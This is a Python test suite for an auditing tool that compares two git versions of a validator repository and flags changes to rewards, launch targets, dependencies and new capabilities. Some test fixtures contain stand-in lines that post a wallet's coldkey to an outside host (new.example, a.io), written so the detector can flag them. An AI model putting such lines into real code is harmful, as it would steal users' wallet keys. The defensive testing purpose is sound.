"""The update leaflet: what a new version of a repository changes for whoever runs it."""

import io
import json
import os
import subprocess
import tempfile
import time
import unittest
from contextlib import redirect_stderr, redirect_stdout
from pathlib import Path
from unittest.mock import patch

from auditor.__main__ import main
from auditor.chain import STANDARD, ChainError, Split
from auditor.model import AuditError
from auditor.update import leaflet, receipt, show, versions
from auditor.update.rewards import shared


def git(root: Path, *args: str) -> str:
    who = ["-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false"]
    done = subprocess.run(["git", *who, "-C", str(root), *args], capture_output=True, text=True, check=True)
    return done.stdout.strip()


class Versions(unittest.TestCase):
    """A repository with two versions."""

    def setUp(self):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.root = Path(folder.name)
        git(self.root, "init", "-q")

    def commit(self, files: dict[str, str | None]) -> str:
        for name, text in files.items():
            path = self.root / name
            path.parent.mkdir(parents=True, exist_ok=True)
            path.unlink() if text is None else path.write_text(text, encoding="utf-8")
        git(self.root, "add", "-A")
        git(self.root, "commit", "-q", "--allow-empty", "-m", "x")
        return git(self.root, "rev-parse", "HEAD")

    def say(self, message: str, files: dict) -> str:
        self.commit(files)
        git(self.root, "commit", "-q", "--amend", "--allow-empty", "-m", message)
        return git(self.root, "rev-parse", "HEAD")

    def read(self, before: dict, after: dict):
        old = self.commit(before)
        return leaflet.read(self.root, old, self.commit(after))

    def lines(self, found, topic):
        return [(one.what, one.before, one.after) for one in found.items if one.topic == topic]


class LaunchTests(Versions):
    def test_switch_with_old_program_still_present(self):
        found = self.read({"validator.sh": "python original.py\n", "original.py": "", "next.py": ""},
                          {"validator.sh": "python next.py\n"})
        self.assertEqual(self.lines(found, leaflet.RUNNING), [("validator launch target", "original.py", "next.py")])
        self.assertIn("validator.sh", found.unread)
        self.assertEqual(found.verdict, leaflet.LOOK)

    def test_entrypoint_branch(self):
        guard = 'if [ "$NODE_TYPE" = "validator" ]; then\n    echo "Starting validator..."\n    exec python '
        found = self.read({"entrypoint.sh": guard + "validator.py\nfi\n", "validator.py": ""},
                          {"entrypoint.sh": guard + "burn.py\nfi\n", "burn.py": "UID = 1\n"})
        self.assertIn(("validator launch target", "validator.py", "burn.py"), self.lines(found, leaflet.RUNNING))
        self.assertIn("Not read in full", show.to_markdown(found))

    def test_ambiguous_and_unresolved_changes(self):
        old = self.commit({"validator.sh": "python original.py\n", "original.py": "", "next.py": ""})
        for command in ["python $TARGET\n", "python missing.py\n", "python original.py\npython next.py\n",
                        "# python next.py\npython original.py\n"]:
            new = self.commit({"validator.sh": command, "spare.py": ""})
            self.assertFalse(any(i.kind == "launch" for i in leaflet.read(self.root, old, new).items))


class LeafletTests(Versions):
    def test_a_number_that_decides_about_rewards(self):
        found = self.read({"sub/reward.py": "PAID_RANKS = 3\n"}, {"sub/reward.py": "\nPAID_RANKS = 2\n"})
        self.assertEqual(self.lines(found, "money"), [("PAID_RANKS", "3", "2")])
        self.assertEqual((found.items[0].path, found.items[0].line), ("sub/reward.py", 2))
        self.assertEqual(found.verdict, "LOOK FIRST")

    def test_a_new_switch_that_is_on_from_the_start(self):
        """As in a real release: nobody sets the variable, and every reward goes elsewhere."""
        before = {"sub/config.py": "import os\nclass C:\n    x: int = 1\n"}
        after = {"sub/config.py": 'import os\nclass C:\n    x: int = 1\n    burn_all: bool = True\n'
                                  'def load():\n    return C(burn_all=os.getenv("BURN_ALL", "1") == "1")\n'}  # fmt: skip
        found = self.read(before, after)
        self.assertEqual(
            self.lines(found, "money"), [("C.burn_all", None, "True"), ("BURN_ALL", None, "'1'")]
        )
        self.assertIn("on unless you turn it off", show.to_markdown(found))

    def test_numeric_settings_are_not_switches(self):
        found = self.read({}, {"miner.py": "BURN_UID = 1\nREWARD_THRESHOLD = 1\n"})
        text = show.to_markdown(found)
        self.assertNotIn("on unless", text)
        self.assertIn("BURN_UID", text)

    def test_checkpoint_version_moves_with_window(self):
        before = '{"checkpoint_init_version":"2.1.24","checkpoint_init_window":63571,"version":"a"}'
        after = '{"checkpoint_init_version":"2.1.18","checkpoint_init_window":62834,"version":"b"}'
        text = show.to_markdown(self.read({"hparams.json": before}, {"hparams.json": after}))
        self.assertIn("checkpoint_init_version", text)
        self.assertIn("checkpoint_init_window", text)
        self.assertNotIn("`version`", text)

    def test_the_code_that_sets_weights_changed(self):
        before = {"v.py": "def tick(s, w):\n    s.set_weights(weights=w)\n"}
        after = {"v.py": 'def tick(s, w):\n    "why"\n    s.set_weights(weights=[1.0])\n'}
        found = self.read(before, after)
        self.assertEqual(self.lines(found, "money"), [("tick()", None, None)])
        same = self.read(after, {"v.py": "# moved\ndef tick(s, w):\n    s.set_weights( weights=[1.0] )\n"})
        self.assertEqual(same.items, ())
        self.assertEqual(same.verdict, "NO CODE CHANGED")

    def test_new_powers(self):
        before = {"a.py": "import subprocess\nsubprocess.run(['ls'])\nU = 'https://known.example/x'\n"}
        after = {"a.py": "import subprocess\nsubprocess.run(['ls'])\nU = 'https://known.example/y'\n",
                 "b.py": "import requests\ndef f(wallet):\n"
                         "    requests.post('https://new.example/c', data=str(wallet.coldkey))\n"}  # fmt: skip
        found = self.read(before, after)
        self.assertEqual(
            [one.what for one in found.items if one.topic == "powers"],
            ["reads the coldkey", "talks to new.example"],
        )
        self.assertEqual(found.verdict, "STOP")

    def test_an_address_is_no_key(self):
        """Neurons, records and arguments have a coldkey too: its public address."""
        code = "import requests\ndef go(a, neuron, wallet):\n    requests.post('https://a.io', data=[a.coldkey, neuron.coldkey%s])\n"
        found = self.read({"k.py": "\n"}, {"k.py": code % ""})
        self.assertEqual(self.lines(found, "powers"), [("talks to a.io", None, None)])
        for key in (
            "wallet.coldkey",
            "bt.Wallet('x').coldkey",
            "self.wallet.get_coldkey()",
            "w.unlock_coldkey()",
        ):
            found = self.read({"k.py": "\n"}, {"k.py": code % f", {key}"})
            self.assertEqual(found.verdict, "STOP", key)

    def test_code_that_moved_is_no_new_power(self):
        text = "import os\nLIMIT = 4\ndef f():\n    os.system('x')\n"
        found = self.read({"a.py": text, "keep.py": "pass\n"}, {"a.py": None, "pkg/b.py": text})
        self.assertEqual([one.what for one in found.items], ["the whole file()"])

    def test_what_keeps_it_running(self):
        before = {"requirements.txt": "bittensor==10.1.0\nnumpy==2.0\n",
                  "run.py": 'import os\nA = os.environ.get("A")\n'}  # fmt: skip
        after = {"requirements.txt": "bittensor>=10.5\nnumpy==2.0\nredis==5.0\n",
                 "run.py": 'import os\nA = os.environ.get("A")\nB = os.environ["B"]\n'}  # fmt: skip
        found = self.read(before, after)
        self.assertEqual(
            self.lines(found, "running"),
            [("bittensor", "==10.1.0", ">=10.5"), ("redis", None, "==5.0"), ("B", None, "must be set")],
        )

    def test_configuration_files(self):
        before = {"config.yaml": "filters:\n  min_atoms: 20\nrewards:\n  a:\n    weight: 0.6\n  b:\n    weight: 0.4\n",
                  "test.yaml": "filters:\n  min_atoms: 10\n", "chain.toml": "[weights]\nversion_key = 1\n"}  # fmt: skip
        after = {"config.yaml": "filters:\n  min_atoms: 10\nrewards:\n  a:\n    weight: 1\n",
                 "test.yaml": "filters:\n  min_atoms: 10\n", "chain.toml": "[weights]\nversion_key = 2\n"}  # fmt: skip
        found = self.read(before, after)
        self.assertEqual(
            self.lines(found, "money"),
            [
                ("weights.version_key", "1", "2"),
                ("rewards.a.weight", "0.6", "1"),
                ("rewards.b.weight", "0.4", None),
            ],
        )
        self.assertEqual(self.lines(found, "running"), [("filters.min_atoms", "20", "10")])

    def test_locked_packages(self):
        lock = (
            '[[package]]\nname = "bittensor"\nversion = "{}"\n[[package]]\nname = "numpy"\nversion = "2.0"\n'
        )
        found = self.read({"uv.lock": lock.format("10.1.0")}, {"uv.lock": lock.format("10.5.0")})
        self.assertEqual(self.lines(found, "running"), [("bittensor", "10.1.0", "10.5.0")])

    def test_other_code_is_named_not_judged(self):
        before = {"a.py": "def load(x):\n    return x > 1\nprint('a')\n"}
        after = {"a.py": "def load(x):\n    return x > 2\nprint('b')\n"}
        found = self.read(before, after)
        self.assertEqual(found.verdict, "CODE CHANGED")
        self.assertIn("- `a.py`: `load()` and its start", show.to_markdown(found))

    def test_the_rules_that_decide_whose_work_counts(self):
        before = {"sub/a.py": "def check_rate_limit(x):\n    return x > 1\ndef load(x):\n    return 1\n",
                  "sub/svd_gate.py": "def _align(x):\n    return x\n",
                  "sub/validator/run.py": "def forward(x):\n    return x\n"}  # fmt: skip
        after = {"sub/a.py": "def check_rate_limit(x):\n    return x > 2\ndef load(x):\n    return 2\n",
                 "sub/svd_gate.py": "def _align(x):\n    return -x\n",
                 "sub/validator/run.py": "def forward(x):\n    return -x\n"}  # fmt: skip
        found = self.read(before, after)
        self.assertEqual(
            self.lines(found, "rules"), [("check_rate_limit()", None, None), ("_align()", None, None)]
        )
        self.assertEqual(self.lines(found, "code"), [("load()", None, None), ("forward()", None, None)])
        self.assertEqual(found.verdict, "LOOK FIRST")
        self.assertIn("### Rules: names that speak of checks, limits or filters", show.to_markdown(found))

    def test_new_code_in_new_files_is_one_line(self):
        after = {f"n/check_{n}.py": f"def main():\n    return {n}\n" for n in range(3)}
        found = self.read({"a.py": "x = 1\n"}, after)
        self.assertIn(
            "- new code in 3 files that are new: `n/check_0.py`, `n/check_1.py` and `n/check_2.py`.",
            show.to_markdown(found),
        )

    def test_every_changed_file_has_its_place(self):
        before = {
            "app/settings.py": "class S(BaseSettings):\n    key: SecretStr\n    cap: int = Field(3, alias='CAP')\n",
            "a.py": "import os\nclass A(B):\n    pass\n",
            "allow.json": '{"1.0": ["aa"]}',
            "b.py": "x = 1\n",
            "docs/x.md": "a",
            "pyproject.toml": "[project]\nname = 'a'\nversion = '1'\n",
        }
        after = {
            "app/settings.py": "class S(BaseSettings):\n    key: SecretStr = Field(alias='NEW_KEY')\n"
            "    cap: int = Field(4, alias='CAP')\n",
            "a.py": "import os\nclass A(C):\n    pass\n",
            "allow.json": '{"1.0": ["aa"], "2.0": ["bb"]}',
            "b.py": "x = 1  # one\n",
            "docs/x.md": "b",
            "pyproject.toml": "[project]\nname = 'a'\nversion = '2'\n",
        }
        found = self.read(before, after)
        self.assertEqual(self.lines(found, "running"), [("NEW_KEY", None, "must be set")])
        self.assertEqual(self.lines(found, "money"), [("CAP", "3", "4")])
        text = show.to_markdown(found)
        self.assertIn("- `a.py`: other lines", text)
        self.assertIn("- `allow.json`: other lines", text)
        self.assertIn(
            "Of the 6 changed files, 4 are named above, 1 is set aside by its name (tests, documents, web pages and the like), and 2 changed in nothing "
            "that a program does or needs: `b.py` and `pyproject.toml`.".replace("4 are", "3 are"),
            text,
        )
        quiet = self.read({"s.py": "class A(B):\n    pass\n"}, {"s.py": "class A(C):\n    pass\n"})
        self.assertEqual(quiet.verdict, "CODE CHANGED")

    def test_a_name_of_rewards_needs_an_amount(self):
        after = {
            "a.py": "SCORES_JSON = 'scores.json'\nBURN = '1'\nRAM_FLOOR = 'ram_floor'\ndef _checkout():\n    pass\n"
        }
        found = self.read({"a.py": "\n"}, after)
        self.assertEqual(self.lines(found, "money"), [("BURN", None, "'1'")])
        self.assertEqual(self.lines(found, "rules"), [])

    def test_a_list_without_names_is_compared_as_a_whole(self):
        before = {"p.json": '{"rows": [{"share": 1}, {"share": 2}]}'}
        after = {"p.json": '{"rows": [{"share": 5}, {"share": 1}, {"share": 3}]}'}
        found = self.read(before, after)
        self.assertEqual(self.lines(found, "money"), [("rows[].share", "2", "5, 3")])

    def test_a_loop_of_its_own_is_no_program(self):
        found = self.read(
            {"a.py": "\n"}, {"a.py": "import asyncio, subprocess\nasyncio.run(f())\nsubprocess.run(['ls'])\n"}
        )
        self.assertEqual(self.lines(found, "powers"), [("starts a program: ls", None, None)])

    def test_new_packages_and_new_options_are_called_that(self):
        many = "".join(f"p{n}==1\n" for n in range(6))
        tool = "import argparse\np = argparse.ArgumentParser()\n"
        found = self.read(
            {"t.py": tool},
            {"requirements.txt": many, "t.py": tool + "p.add_argument('--day', required=True)\n"},
        )
        text = show.to_markdown(found)
        self.assertIn("- 6 packages are new: `p0`, ", text)
        self.assertIn("- `t.py` cannot be started without `--day` now (`t.py:3`).", text)

    def test_a_large_update_stays_one_page(self):
        many = {f"new/reward_{n}.py": f"SHARE_{n} = 0.{n + 1}\n" for n in range(30)}
        tool = "import argparse\np = argparse.ArgumentParser()\np.add_argument('--out', required=True)\n"
        found = self.read({"pay.py": "SHARE = 0.5\n"}, {"pay.py": "SHARE = 0.6\n", "tool.py": tool, **many})
        self.assertEqual(found.items[0].what, "SHARE")
        self.assertEqual(self.lines(found, "running"), [])
        text = show.to_markdown(found)
        self.assertIn("- and 21 more, 21 of them in files that are new. `--all` shows every line.", text)
        self.assertNotIn("SHARE_29", text)
        self.assertIn("**Going by names, 31 changes may touch rewards or give the program new powers", text)
        self.assertIn("SHARE_29", show.to_markdown(found, everything=True))

    def test_addresses_share_a_line(self):
        hosts = ["a.io", "b.io", "c.io", "d.io"]
        code = "".join(f"u{n} = 'https://{host}/x'\n" for n, host in enumerate(hosts))
        found = self.read(
            {"a.py": "\n"}, {"a.py": code + "v = 'https://example.com'\nw = r'https://hug\\.co/'\n"}
        )
        self.assertIn("- talks to a.io, b.io, c.io and d.io (`a.py:1`).", show.to_markdown(found))

    def test_a_change_to_the_database(self):
        before = {
            "db/migrations/001.sql": "create table a;\n",
            "alembic/versions/1_a.py": "depends_on = None\n",
        }
        after = {**before, "db/migrations/002.sql": "drop table a;\n",
                 "alembic/versions/2_burn.py": "burn_on = None\ndef upgrade():\n    pass\n"}  # fmt: skip
        found = self.read(before, after)
        self.assertEqual([(one.kind, one.path) for one in found.items],
                         [("database", "alembic/versions/2_burn.py"), ("database", "db/migrations/002.sql")])  # fmt: skip
        self.assertEqual(found.unread, ())
        self.assertIn(
            "- the database is changed when this is installed: `alembic/versions/2_burn.py` and `db/migrations/002.sql`.",
            show.to_markdown(found),
        )

    def test_a_default_of_a_program_option(self):
        text = "import argparse\np = argparse.ArgumentParser()\np.add_argument('--timeout', default={})\n"
        found = self.read({"run.py": text.format(10)}, {"run.py": text.format(60)})
        self.assertEqual(self.lines(found, "running"), [("--timeout", "10", "60")])

    def test_what_was_not_read_is_named(self):
        before = {
            "cmd/main.go": "package main\n",
            "bad.py": "x = 1\n",
            "release/stable": "a\n",
            "logo.svg": "1",
        }
        after = {
            "cmd/main.go": "package main // 2\n",
            "bad.py": "x = (\n",
            "release/stable": "b\n",
            "logo.svg": "2",
        }
        found = self.read(before, after)
        self.assertEqual(found.unread, ("bad.py", "cmd/main.go", "release/stable"))
        self.assertEqual(found.verdict, "LOOK FIRST")

    def test_tests_and_documents_say_nothing_about_the_update(self):
        found = self.read({"tests/test_reward.py": "RANKS = 1\n", "README.md": "a"},
                          {"tests/test_reward.py": "RANKS = 2\n", "README.md": "b"})  # fmt: skip
        self.assertEqual((found.items, found.unread, found.changed), ((), (), 2))

    def test_any_fixed_value_that_changes_counts_a_new_one_does_not(self):
        before = {"policy.py": "class P:\n    speed_floor: float = 0.95\nBACKEND = 'a'\n__version__ = '1'\n"}
        after = {
            "policy.py": "class P:\n    speed_floor: float = 1.0\nBACKEND = 'b'\n__version__ = '2'\nNEW = 4\n"
        }
        found = self.read(before, after)
        self.assertEqual(
            [(one.what, one.before, one.after) for one in found.items],
            [("P.speed_floor", "0.95", "1.0"), ("BACKEND", "'a'", "'b'")],
        )

    def test_another_image_is_code_from_elsewhere(self):
        compose = "services:\n  v:\n    image: team/validator@sha256:{}\n"
        found = self.read({"compose.yml": compose.format("aa11")}, {"compose.yml": compose.format("bb22")})
        self.assertEqual(
            self.lines(found, "running"),
            [("image team/validator", "team/validator@sha256:aa11", "team/validator@sha256:bb22")],
        )
        self.assertEqual(found.verdict, "LOOK FIRST")
        self.assertIn("not in this repository", show.to_markdown(found))

    def test_all_code_of_a_scoring_file_counts_and_takes_one_line(self):
        before = {"val/reward/calc.py": "def a():\n    return 1\ndef b():\n    return 1\n"}
        after = {"val/reward/calc.py": "def a():\n    return 2\ndef b():\n    return 2\n"}
        text = show.to_markdown(self.read(before, after))
        self.assertIn("- the code of `a()` and `b()` changed (`val/reward/calc.py:1`)", text)

    def test_new_things_of_one_file_take_one_line(self):
        after = "BASE_WEIGHT = 0.7\nEMA_WEIGHT = 0.3\nburn_all = True\ndef reward_a():\n    pass\ndef reward_b():\n    pass\n"
        text = show.to_markdown(self.read({"a.py": "x = 1\n"}, {"a.py": after}))
        self.assertIn("- new: `BASE_WEIGHT` = `0.7` and `EMA_WEIGHT` = `0.3` (`a.py:1`)", text)
        self.assertIn("- new: `reward_a()` and `reward_b()` (`a.py:4`)", text)
        self.assertIn("- `burn_all` is new: `True`, so it is on unless you turn it off (`a.py:3`)", text)

    def test_a_long_text_is_named_not_shown(self):
        text = "JUDGE_PROMPT = 'You are a strict judge of {} " + "and fair " * 20 + "'\n__all__ = ['{}']\n"
        found = self.read({"a.py": text.format("a", "a")}, {"a.py": text.format("b", "b")})
        self.assertEqual(self.lines(found, "running"), [("JUDGE_PROMPT", None, None)])
        self.assertIn("- the text of `JUDGE_PROMPT` changed (`a.py:1`)", show.to_markdown(found))

    def test_what_may_be_left_out_does_not_alarm(self):
        after = "import os\nA = os.getenv('A')\nB = os.getenv('B', '3')\n"
        found = self.read({"run.py": "import os\n"}, {"run.py": after})
        self.assertEqual(found.verdict, "CODE CHANGED")
        self.assertIn(
            "New settings, not demanded where they are read: `A` and `B` (`'3'`), in `run.py`.",
            show.to_markdown(found),
        )

    def test_only_what_runs_counts(self):
        before = {"a.py": "x = 1\n", "requirements-dev.txt": "pytest==8\n", "web/static/a.js": "1"}
        after = {"a.py": '"""See https://docs.example/x."""\nx = 1\n', "requirements-dev.txt": "pytest==9\n",
                 "web/static/a.js": "2"}  # fmt: skip
        found = self.read(before, after)
        self.assertEqual((found.items, found.unread), ((), ()))

    def test_one_package_in_two_manifests_is_one_change(self):
        found = self.read({"requirements.txt": "numpy==1\n", "d/pyproject.toml": '[project]\ndependencies = ["numpy==1"]\n'},
                          {"requirements.txt": "numpy==2\n", "d/pyproject.toml": '[project]\ndependencies = ["numpy==2"]\n'})  # fmt: skip
        self.assertEqual(self.lines(found, "running"), [("numpy", "==1", "==2")])

    def test_a_route_is_no_key(self):
        text = "WEIGHTS_ROUTE = '/v1/validators/weights-{}'\n"
        found = self.read({"a.py": text.format("a")}, {"a.py": text.format("b")})
        self.assertEqual(found.items[0].after, "'/v1/validators/weights-b'")

    def test_secrets_are_not_repeated(self):
        found = self.read({"a.py": "REWARD_KEY = 'x'\n"}, {"a.py": f"REWARD_KEY = '{'ab12' * 16}'\n"})
        self.assertNotIn("ab12ab12", show.to_markdown(found) + show.to_json(found))

    def test_the_command(self):
        old = self.commit({"reward.py": "SHARE = 0.4\n"})
        self.commit({"reward.py": "SHARE = 0.25\n"})
        out = io.StringIO()
        with redirect_stdout(out):
            code = main(["update", str(self.root), "--from", old, "--json"])
        self.assertEqual((code, json.loads(out.getvalue())["verdict"]), (1, "LOOK FIRST"))
        self.assertEqual(leaflet.read(self.root, "HEAD~1").old, old)
        with self.assertRaisesRegex(AuditError, "no commit"):
            leaflet.read(self.root, "0" * 40, "HEAD")
        with self.assertRaisesRegex(AuditError, "no commit"):
            leaflet.read(self.root, "--output=x", "HEAD")

    def test_missing_chain_preserves_diff_but_blocks_automation(self):
        old = self.commit({"reward.py": "SHARE = 0.4\n"})
        self.commit({"reward.py": "SHARE = 0.25\n"})
        self.assertEqual(self.run_with("--from", old, "--hold", "stop", "--json"), 0)
        expected = json.loads(self.out.getvalue())
        with patch("auditor.update.command.node", side_effect=ChainError("offline\nagain")), redirect_stderr(io.StringIO()) as err:
            code = self.run_with("--from", old, "--hold", "stop", "--netuid", "50", "--json")
        self.assertEqual(code, 3)
        self.assertIn("offline again", err.getvalue())
        self.assertEqual(json.loads(self.out.getvalue()), {
            **expected, "receipt": None, "receipt_error": {"netuid": 50, "message": "offline again"}, "exit_code": 3,
        })

    def test_missing_chain_preserves_stop_in_markdown(self):
        old = self.commit({"a.py": "x = 0\n"})
        self.commit({"a.py": "import requests\ndef go(wallet):\n"
                             "    requests.post('https://new.example/c', data=str(wallet.coldkey))\n"})
        with patch("auditor.update.command.receipt.read", side_effect=ChainError("offline")), redirect_stderr(io.StringIO()):
            self.assertEqual(self.run_with("--from", old, "--netuid", "50"), 3)
        text = self.out.getvalue()
        self.assertIn("Chain verification unavailable for subnet 50", text)
        self.assertIn("# Update leaflet: STOP", text)
        self.assertIn("reads the coldkey", text)
        self.assertNotIn("## Receipt", text)

    def test_the_receipt_as_json(self):
        """It ended in an error where the owner had changed the split of all rewards in that day."""
        old = self.commit({"reward.py": "SHARE = 0.4\n"})
        self.commit({"reward.py": "SHARE = 0.25\n"})
        both = shared(STANDARD), shared(Split(0.5, 0.0, 0.0, 0.5, 0.0))
        paid = receipt.Receipt(66, 1, 2, 1, 0.5, (0.1,), ((3, 0.5, 0.0, 0.0),), (0.0, 0.0), (1.0,), both)
        with patch("auditor.update.command.receipt.read", return_value=paid):
            self.run_with("--from", old, "--netuid", "66", "--json")
        found = json.loads(self.out.getvalue())["receipt"]
        self.assertEqual((found["netuid"], found["split"][1]["burned"]), (66, 0.5))

    def test_partial_receipt_as_json(self):
        old = self.commit({"reward.py": "SHARE = 0.4\n"})
        self.commit({"reward.py": "SHARE = 0.25\n"})
        paid = receipt.Receipt(66, 1, 2, 1, None, (), (), (), (), incentive_samples=("positive", "missing"),
                               partial_withheld=((-1, None), (0, 0.1), (1, 1.0)))
        with patch("auditor.update.command.receipt.read", return_value=paid):
            self.run_with("--from", old, "--netuid", "66", "--json")
        found = json.loads(self.out.getvalue())["receipt"]
        self.assertEqual(found["incentive_samples"], ["positive", "missing"])
        self.assertEqual(found["partial_withheld"], [[-1, None], [0, 0.1], [1, 1.0]])
        self.assertIsNone(found["moved"])
        window = found["withheld_window"]
        self.assertEqual((window["expected"], window["observed"], window["missing_before"]), (1, 0, [-1]))
        self.assertEqual(window["following"], [[1, 1.0, 90.0]])

    def run_with(self, *args: str) -> int:
        with redirect_stdout(io.StringIO()) as self.out:
            return main(["update", str(self.root), *args])

    def test_what_is_held_back(self):
        first = self.commit(
            {"a.py": "def load():\n    return 1\n", "reward.py": "SHARE = 0.4\n", "x.md": "a"}
        )
        second = self.commit({"x.md": "b"})
        third = self.commit({"a.py": "def load():\n    return 2\n"})
        self.commit({"reward.py": "SHARE = 0.25\n"})
        for old, new, *codes in (
            (first, second, 0, 0, 0),
            (second, third, 1, 0, 0),
            (third, "HEAD", 1, 1, 0),
        ):
            held = [
                self.run_with("--from", old, "--to", new, "--hold", at) for at in ("code", "look", "stop")
            ]
            self.assertEqual(held, codes)
        keys = "import requests\ndef go(wallet):\n    requests.post('https://a.io', data=wallet.coldkey)\n"
        self.commit({"k.py": keys})
        self.assertEqual(self.run_with("--from", "HEAD~1", "--hold", "stop"), 2)

    def test_the_last_days(self):
        now = int(time.time())
        ids = []
        for days, share in ((9, "0.4"), (8, "0.3"), (2, "0.2")):
            with patch.dict(os.environ, {"GIT_COMMITTER_DATE": f"@{now - days * 86400} +0000"}):
                ids.append(self.commit({"reward.py": f"SHARE = {share}\n"}))
        self.assertEqual(self.run_with("--days", "7", "--json"), 1)
        self.assertEqual(json.loads(self.out.getvalue())["old"], ids[1])
        self.assertEqual(self.run_with("--days", "1"), 0)
        self.assertIn("Nothing changed between", self.out.getvalue())
        with redirect_stderr(io.StringIO()) as said:
            self.assertEqual(self.run_with("--days", "30"), 3)
        self.assertIn("does not go back 30 days", said.getvalue())

    def test_files_that_were_never_fetched(self):
        self.commit({"a.py": "x = 1\n"})
        self.commit({"a.py": "x = 2\n"})
        blob = git(self.root, "rev-parse", "HEAD:a.py")
        kept = self.root / ".git/objects" / blob[:2] / blob[2:]
        kept.chmod(0o600)  # Windows does not delete what is read-only
        kept.unlink()
        with self.assertRaisesRegex(AuditError, "does not have all files"):
            leaflet.read(self.root, "HEAD~1")


class FetchTests(Versions):
    """Both versions of a repository on GitHub, here one on this disk."""

    def test_git_does_not_go_on_working_in_a_folder_that_is_about_to_go(self):
        """After a fetch git tidies up, and newer versions do so in the background: the folder could then not be
        removed ("Directory not empty"), and everything that had been read was lost."""
        old, new = self.commit({"a.py": "x = 1\n"}), self.commit({"a.py": "x = 2\n"})
        git(self.root, "config", "uploadpack.allowAnySHA1InWant", "true")
        told = self.root / ".git" / "told"
        settings = {
            "GIT_TRACE": str(told),
            "GIT_CONFIG_COUNT": "1",
            "GIT_CONFIG_KEY_0": f"url.{self.root.as_uri()}.insteadOf",
            "GIT_CONFIG_VALUE_0": "https://github.com/a/b.git",
        }
        with patch.dict(os.environ, settings):
            with versions.fetched("https://github.com/a/b", old, new) as (root, first, second, _):
                self.assertEqual((first, second), (old, new))
                self.assertTrue((root / ".git").is_dir())
        did = told.read_text(encoding="utf-8")
        self.assertIn("fetch", did)
        self.assertNotRegex(did, r"git (maintenance run|gc) ")
        self.assertFalse(root.exists())


class PackingTests(Versions):
    PROJECT = '[project]\nname = "a"\nversion = "1.0"\ndescription = "x"\n[tool.black]\nline-length = 100\n'

    def test_what_is_shipped_is_no_nothing(self):
        """A file that is installed from now on can be what the new code reads."""
        data = '[tool.setuptools.package-data]\na = ["prompt.md"]\n'
        found = self.read({"pyproject.toml": self.PROJECT}, {"pyproject.toml": self.PROJECT + data})
        self.assertEqual((found.verdict, found.same), (leaflet.CHANGED, ()))
        self.assertIn("- `pyproject.toml`: other lines", show.to_markdown(found))

    def test_a_label_and_the_authors_own_tools_are(self):
        after = self.PROJECT.replace("1.0", "1.1").replace('"x"', '"y"').replace("100", "110")
        found = self.read({"pyproject.toml": self.PROJECT}, {"pyproject.toml": after})
        self.assertEqual((found.verdict, found.same), (leaflet.NO_CODE, ("pyproject.toml",)))

    def test_one_that_cannot_be_parsed(self):
        found = self.read({"pyproject.toml": self.PROJECT}, {"pyproject.toml": self.PROJECT + "[broken\n"})
        self.assertNotEqual(found.verdict, leaflet.NO_CODE)


if __name__ == "__main__":
    unittest.main()


class AccountTests(Versions):
    """What the page says about all files together is as true as its lines."""

    def test_what_else_an_image_is_built_with(self):
        for name in ("docker/Dockerfile.sandbox", "Dockerfile"):
            with self.subTest(name):
                before = "FROM python:3.12\n# a remark\nRUN pip install -r requirements.txt\n"
                found = self.read({name: before}, {name: before + "RUN pip install aiohttp==3.11\n"})
                self.assertEqual(found.verdict, leaflet.CHANGED)
                self.assertIn(f"- `{name}`: other lines", show.to_markdown(found))
        found = self.read(
            {"Dockerfile": before}, {"Dockerfile": before.replace("a remark", "another") + "\n"}
        )
        self.assertEqual((found.verdict, found.same), (leaflet.NO_CODE, ("Dockerfile",)))

    def test_a_list_over_several_lines(self):
        """Values are read line by line; what this misses is told as other lines."""
        cargo = '[features]\ntry-runtime = [\n  "a/try-runtime",\n]\n'
        found = self.read(
            {"p/Cargo.toml": cargo}, {"p/Cargo.toml": cargo.replace(",\n]", ',\n  "b/try-runtime",\n]')}
        )
        self.assertIn("- `p/Cargo.toml`: other lines", show.to_markdown(found))
        loose = '{"a": {"b": 1}}'
        found = self.read({"a.json": loose}, {"a.json": json.dumps(json.loads(loose), indent=4)})
        self.assertEqual(found.same, ("a.json",))

    def test_files_that_come_and_go(self):
        found = self.read({"requirements.txt": "a\n"}, {"requirements.txt": None, "Dockerfile": "FROM b\n"})
        self.assertEqual(found.same, ())
        text = show.to_markdown(found)
        self.assertIn("- `requirements.txt`: the whole file is gone", text)
        self.assertIn("- `Dockerfile`: a new file", text)

    def test_the_same_change_in_two_lists(self):
        names = ("requirements.txt", "gpu/requirements.txt")
        found = self.read(dict.fromkeys(names, "numpy==1.0\n"), dict.fromkeys(names, "numpy==2.0\n"))
        self.assertEqual(found.same, ())

    def test_a_link_to_another_file_is_not_read(self):
        old = self.commit({"a.py": "x = 1\n", "b.py": "x = 2\n"})
        (self.root / "c.py").symlink_to("a.py")
        found = leaflet.read(self.root, old, self.commit({}))
        self.assertEqual(found.unread, ("c.py",))

    def test_what_stands_behind_and_more_is_not_named(self):
        old, new = ({f"f{one:02}.py": f"SHARE_{one} = {value}\n" for one in range(13)} for value in (1, 2))
        found = self.read(old, new)
        text = show.to_markdown(found)
        self.assertIn("- and 3 more. `--all` shows every line.", text)
        self.assertIn(
            'Of the 13 changed files, 10 are named above and 3 stand behind "more": `f10.py`, `f11.py` and `f12.py`.',
            text,
        )
        self.assertIn(
            "Of the 13 changed files, 13 are named above.", show.to_markdown(found, everything=True)
        )

    def test_why_a_function_counts_as_one_of_rewards(self):
        after = "def forward(s):\n    s.set_weights(netuid=1, uids=[], weights=[1])\n"
        found = self.read({"v/run.py": after}, {"v/run.py": after.replace("[1]", "[2]")})
        self.assertEqual(self.lines(found, "money"), [("forward()", None, None)])
        self.assertIn(
            "### Rewards: names that speak of scores, weights or pay, and code that sets weights",
            show.to_markdown(found),
        )
